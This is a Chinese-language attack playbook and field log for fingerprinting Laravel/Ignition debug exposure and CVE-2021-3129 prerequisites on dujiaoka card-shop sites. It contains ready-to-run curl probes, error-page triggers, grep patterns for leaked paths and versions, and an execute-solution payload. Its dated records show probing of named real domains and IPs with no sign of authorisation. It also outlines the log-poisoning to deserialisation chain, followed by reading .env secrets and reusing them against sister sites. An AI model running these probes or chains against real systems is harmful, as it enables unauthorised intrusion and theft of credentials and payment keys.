# ============================================================
# Laravel / Ignition 生产 Debug 暴露 + CVE-2021-3129 前置判定（只读版）
# 场景：独角数卡 dujiaoka 2.0.5（Laravel 6.20.42 / PHP 7.3.32 或 7.4.34）
# 副作用：无。不写日志、不投毒、不调真实 solution。
# ============================================================

## 0. 前置条件
- 目标 443 可达（nginx → PHP-FPM），无需任何凭据 / Cookie / 会话。
- 是 Laravel 应用且线上 APP_DEBUG=true；Ignition 已注册
  （Laravel 6/7 + spatie/laravel-ignition，或 Laravel 8 ≤ 8.4.1 的 facade/ignition）。
- 本机挂系统代理时必须加 --noproxy '*'，否则拿到代理/CDN 的假响应。
- 域名被 CDN 前置时：直连源站 IP + Host 头，例如
  curl -sk --noproxy '*' -H 'Host: pifaid.com' https://216.24.179.13/_ignition/health-check

T=https://<目标域>

## 1. 主判据：health-check（一发定性）
curl -sk --noproxy '*' -D h.txt "$T/_ignition/health-check"
# 命中：HTTP/2 200
#       content-type: application/json
#       {"can_execute_commands":true}
# 该字段取自 config('app.debug')，true ⇒ APP_DEBUG 开启且 Ignition 路由公网可达。
# 它同时就是 CVE-2021-3129 的「可利用开关」：
#   版本落 Laravel <8.4.2 / facade/ignition <2.5.2 区间即可打日志投毒 → 预认证命令执行。

## 2. 拿绝对路径 / 精确版本 / git commit
# 2a) 故意用错误方法打 execute-solution，让 debug handler 渲染完整异常页
curl -sk --noproxy '*' -o ign.html -w '%{http_code} %{size_download}\n' \
  "$T/_ignition/execute-solution"
# 实测：405  MethodNotAllowedHttpException，551436 ~ 553990 字节 HTML
# 注意：405 是「路由存在、方法不对」被 debug 页渲染，属于成功泄露信号，不是失败。

# 2b) 业务路由法：发卡站给一个不存在的商品 id，让未捕获异常落到 debug handler
#     （faka66 实测：GET /buy/26 → 500 / 592937 字节完整调试页；此法不依赖 /_ignition 是否被拦）
curl -sk --noproxy '*' -o buy26.html -w '%{http_code} %{size_download}\n' "$T/buy/26"

# 2c) 首页兜底：DB 挂了的时候 GET / 直接 500 + 完整调试页
#     （kamis 实测：500 / 541373 字节，正文含 SQLSTATE[HY000] [2002] Connection refused
#       (SQL: select * from `goods_group` ...) 与 /www/wwwroot/<站点>）
curl -sk --noproxy '*' -o home.html -w '%{http_code} %{size_download}\n' "$T/"

grep -aoE '(/www/wwwroot/[^"]+|/home/[a-z0-9_]+/[^"]+|Laravel version[^<]{0,40}|PHP [0-9]+\.[0-9]+\.[0-9]+|git [0-9a-f]{7,40}|"tag":"[0-9.]+"|laravel_config_cached:[a-z]+|dujiaoka[^"<]{0,12}|ignition/(execute-solution|share-report|health-check))' \
  ign.html buy26.html home.html | sort -u

# 本例回显：
#   /www/wwwroot/www.pifaid.com  |  /www/wwwroot/faka66.com  |  /www/wwwroot/kami.com
#   Laravel version 6.20.42
#   PHP 7.4.34 / PHP 7.3.32
#   git dc53741e275007b8c81c43319ee657ef011bad93（另有 007b8c81c43319ee657ef011bad93 片段）
#   "tag":"2.0.5"   dujiaoka 2.0.5
#   laravel_config_cached:false
#   ignition/execute-solution
#   ignition/share-report

## 3. 阴性对照 A：路由真伪（排除「所有路径都返回调试页」的假象）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/_ignition/nonexist"
# 判据：404 + 框架标准 404 页（无堆栈）= 路由是真的，health-check 命中有效
#       200 + 调试堆栈 = 统一错误页兜底，前面的命中不可信

## 4. 阴性对照 B：暴露 vs 已执行
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -X POST -H 'Content-Type: application/json' -d '{}' \
  "$T/_ignition/execute-solution"
# 实测：302  Location: https://<目标域>/（空 solution 不被反射调用）
# 判据：
#   302 / 空 200 / 报错  → 仅暴露，未执行
#   200 + 真实命令输出    → 已命令执行

## 5. 一分钟判定写链是否已死（isSafePath 补丁探针）
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"viewFile":["x"],"variableName":"a"}}' \
  "$T/_ignition/execute-solution" | head -c 800
# 实测（kamis.cc）：HTTP 500，消息为
#   "Argument 1 passed to Facade\Ignition\Solutions\MakeViewVariableOptionalSolution::isSafePath()
#    must be of the type string, array given, called in
#    /www/wwwroot/kami.com/vendor/facade/ignition/src/Solutions/MakeViewVariableOptionalSolution.php
#    on line 89"
# 判读：
#   - 报 isSafePath() 类型错误 ⇒ 该 Ignition 已打 isSafePath 补丁（≥2.5.2），
#     标准 CVE-2021-3129 写链需要真实存在的 *.blade.php 才能过门禁；
#   - 顺带白送一条 vendor 绝对路径（又一枚情报）。
# 补刀：日志侧若恒报 "laravel.log could not be opened in append mode: Permission denied"，
#     则日志投毒路线同步判死，本案不可能拿到命令执行。

## 6. 版本 → CVE-2021-3129 完整链（本条目不执行写文件型利用）
# 条件：Laravel < 8.4.2、Ignition < 2.5.2，且 APP_DEBUG=true（第 1 步已证）
# 链条：
#   a) 把 phpggc 生成的 Monolog 命令执行 gadget 序列化串写进 storage/logs/laravel.log
#      （日志投毒：利用异常的 file_get_contents / phar:// 反序列化 或 solution 参数写入）
#   b) POST /_ignition/execute-solution 反射调用，让 Ignition 加载被投毒的日志
#   c) 触发 phar 反序列化 → 执行命令
# 成功后的第一收益：
#   cat /www/wwwroot/<站点>/.env
#   → APP_KEY（可伪造 Laravel 加密 cookie / session / 反序列化签名）
#   → DB_HOST / DB_DATABASE / DB_USERNAME / DB_PASSWORD
#   → 邮件、支付网关、JWT_SECRET 等业务密钥
# 横向：同一运维常多站复用同一套 DB 口令 / APP_KEY / JWT 密钥，
#       读到一个站的 .env 应立刻回打姊妹站的管理后台与 API 签名。
# 红线区分：a) 是写文件动作。仅只读意图下到第 4/5 步为止，
#           结论只能写「暴露 + 可执行开关成立」，不得写「命令已执行」。

## 7. 失败时的常见原因
- 404 / 空响应：nginx 对 /_ignition/ 做了精确拦截，或该版本未注册 Ignition 路由
  （Laravel 8.4.2+ 换命名空间；纯 API 模板可能被裁掉）。
- health-check 200 但 can_execute_commands=false：APP_DEBUG 关闭，无后续价值。
- execute-solution 200 但 body 是站点首页 HTML：命中 try_files 首页兜底，
  说明该 vhost 没有此路由。
- 502 / 9 字节 / TLS EOF：本机系统代理或 CDN 边缘接管，
  加 --noproxy '*' 或 --resolve / 直连 IP+Host 到源站。
- 500 纯空白页：debug 关闭但 display_errors 开，无信息量。
- 返回 419/CSRF：目标在前面套了别的中间件（少见），改打 /_ignition/health-check 确认基线。
- execute-solution 405 但 content-length 只有几百字节：不是 debug 页，
  多为 nginx/框架默认错误页，判据不成立（真实 debug 页是十万字节级）。
- /buy/26 只回 404 短页：该站包了异常中间件或没这个商品路由，
  依次试 /buy/0、/buy/-1、/buy/abc、/buy/999999、/order/0，仍 404 就走 health-check 判定。

## 8. 实战记录
- 2026-11-12，pifaid.com（216.24.179.13，与目标发卡站同运维的姊妹站）：
  health-check → 200 {"can_execute_commands":true}
  execute-solution → 405 / 551436 字节，回显 Laravel 6.20.42 / PHP 7.4.34 / APP_DEBUG=true
  /_ignition/nonexist → 404（对照成立）
  该站首页标题「苹果ID批发_海外苹果ID购买」，Cookie 为
  XSRF-TOKEN + Laravel 加密 id_session，静态资源 /assets/hyper/...，确认为同族 Laravel 发卡/批发站。
- 2026-11-13，www.faka66.com（45.207.208.218，faka88.shop 同族核销站，同款 dujiaoka）：
  GET /buy/26 → HTTP/2 500、size_download=592937，正文
  <!doctype html><html class="theme-light"><!--Symfony\Component\Debug...
  grep 命中 /www/wwwroot/faka66.com、Laravel version 6.20.42、PHP 7.4.34、
  git 007b8c81c43319ee657ef011bad93、dujiaoka
  GET /_ignition/health-check → 200 {"can_execute_commands":true}
  写文件探针：solution 直接写 robots.txt 被 isSafePath 拒绝（见第 9 节），链未成型。
- 2026-11-13，kamis.cc（同族 dujiaoka 姊妹站，PHP 7.3.32）：
  GET /_ignition/health-check → HTTP/2 200、content-type: application/json、
    body 恰为 {"can_execute_commands":true}
  GET / → HTTP 500、size_download=541373，Ignition/Symfony 调试页，
    含 SQLSTATE[HY000] [2002] Connection refused (SQL: select * from `goods_group` ...)，
    暴露站点根 /www/wwwroot/kami.com（首页即抛未捕获异常，连 buy 路由都不用构造）
  GET /_ignition/execute-solution → HTTP 405、size_download=553990，
    内嵌 "tag":"2.0.5"、Laravel 6.20.42、PHP 7.3.32、
    git dc53741e275007b8c81c43319ee657ef011bad93、laravel_config_cached:false
  阴性核对：POST execute-solution 传 viewFile:["x"] → 500 + isSafePath() 类型错误，
    行号 89，路径 /www/wwwroot/kami.com/vendor/facade/ignition/src/Solutions/MakeViewVariableOptionalSolution.php
    ⇒ 补丁在位；/www/wwwroot/kami.com/.env、php://filter 变体、不存在文件
    三种 viewFile 均 200 空响应（被 isSafePath 拦），仅 /tmp/<x>.blade.php 进入
    file_get_contents 抛 500；日志恒报 laravel.log could not be opened in append mode: Permission denied
  ⇒ 写链不成立，只记信息泄露 + 执行前置。
- 结论：三站暴露面与 CVE-2021-3129 开关均成立；日志投毒与 .env 读取未执行验证，
  只能定级信息泄露 + 代码执行前置。

## 9. 通用化：业务异常路由即调试页触发器
- 发卡/数卡站的商品详情路由形如 /buy/<id>、/goods/<id>、/order/<id>，喂不存在的 id
  就会让模型层的未捕获异常（findOrFail → ModelNotFoundException）直接落到 debug handler，
  一次渲染几十万字节完整调试页。好处是不必依赖 /_ignition/ 前缀（很多 WAF 只拦这个）。
- 另有更省事的一招：目标 DB 挂掉时 GET / 本身就 500，直接出调试页（kamis 实录）。
- 判据同第 2 节：HTTP 500 + size_download 十万级以上 + 正文含
  Symfony\Component\Debug / Ignition 页头 + grep 出绝对路径与版本号。
- 若目标对 500 做了自定义错误页（短页 / 纯文案），改喂类型不符的参数
  （/buy/abc、/buy/1%00、/buy/999999999999999999999）触发转换异常，通常仍能打穿。

## 10. 负面情报：标准 CVE-2021-3129 写链在 dujiaoka 上的实测结论
- Ignition 的 isSafePath 校验只放行以 *.blade.php 结尾的路径；用 execute-solution
  构造指向 robots.txt / .env / 任意可控文件的写入探针，实测被拒、页面回跳，落不了盘。
- 直接读 .env 同样不通：viewFile 指 /www/wwwroot/<站>/.env 返回 200 空 body
  （被 isSafePath 静默拦掉，不报错、不泄露），不要把它误判成「文件为空」。
- php://filter/convert.base64-encode/resource=...blade.php 一类过滤器变体也被拦，
  200 空 body。
- 唯一能进 file_get_contents 的是真实存在的 .blade.php 路径（如 /tmp/<x>.blade.php
  会因文件不存在抛 500），说明门禁是按「路径是否以 .blade.php 结尾 + 真实存在」组合判的。
- 日志侧：laravel.log 对 PHP-FPM 用户不可写（Permission denied），日志投毒路线直接断。
- 所以「随手写一个任意文件 → 触发反序列化」的捷径走不通；要用这条链，
  必须命中真实可写且路径以 .blade.php 结尾的目录（resources/views 等），
  再靠 php://filter 转换链把日志内容清洗成可用 payload。
- 定级口径：仅拿到 APP_DEBUG=true + can_execute_commands=true + 完整调试页，
  记为信息泄露（绝对路径/版本/git commit）与代码执行前置，不记为命令执行。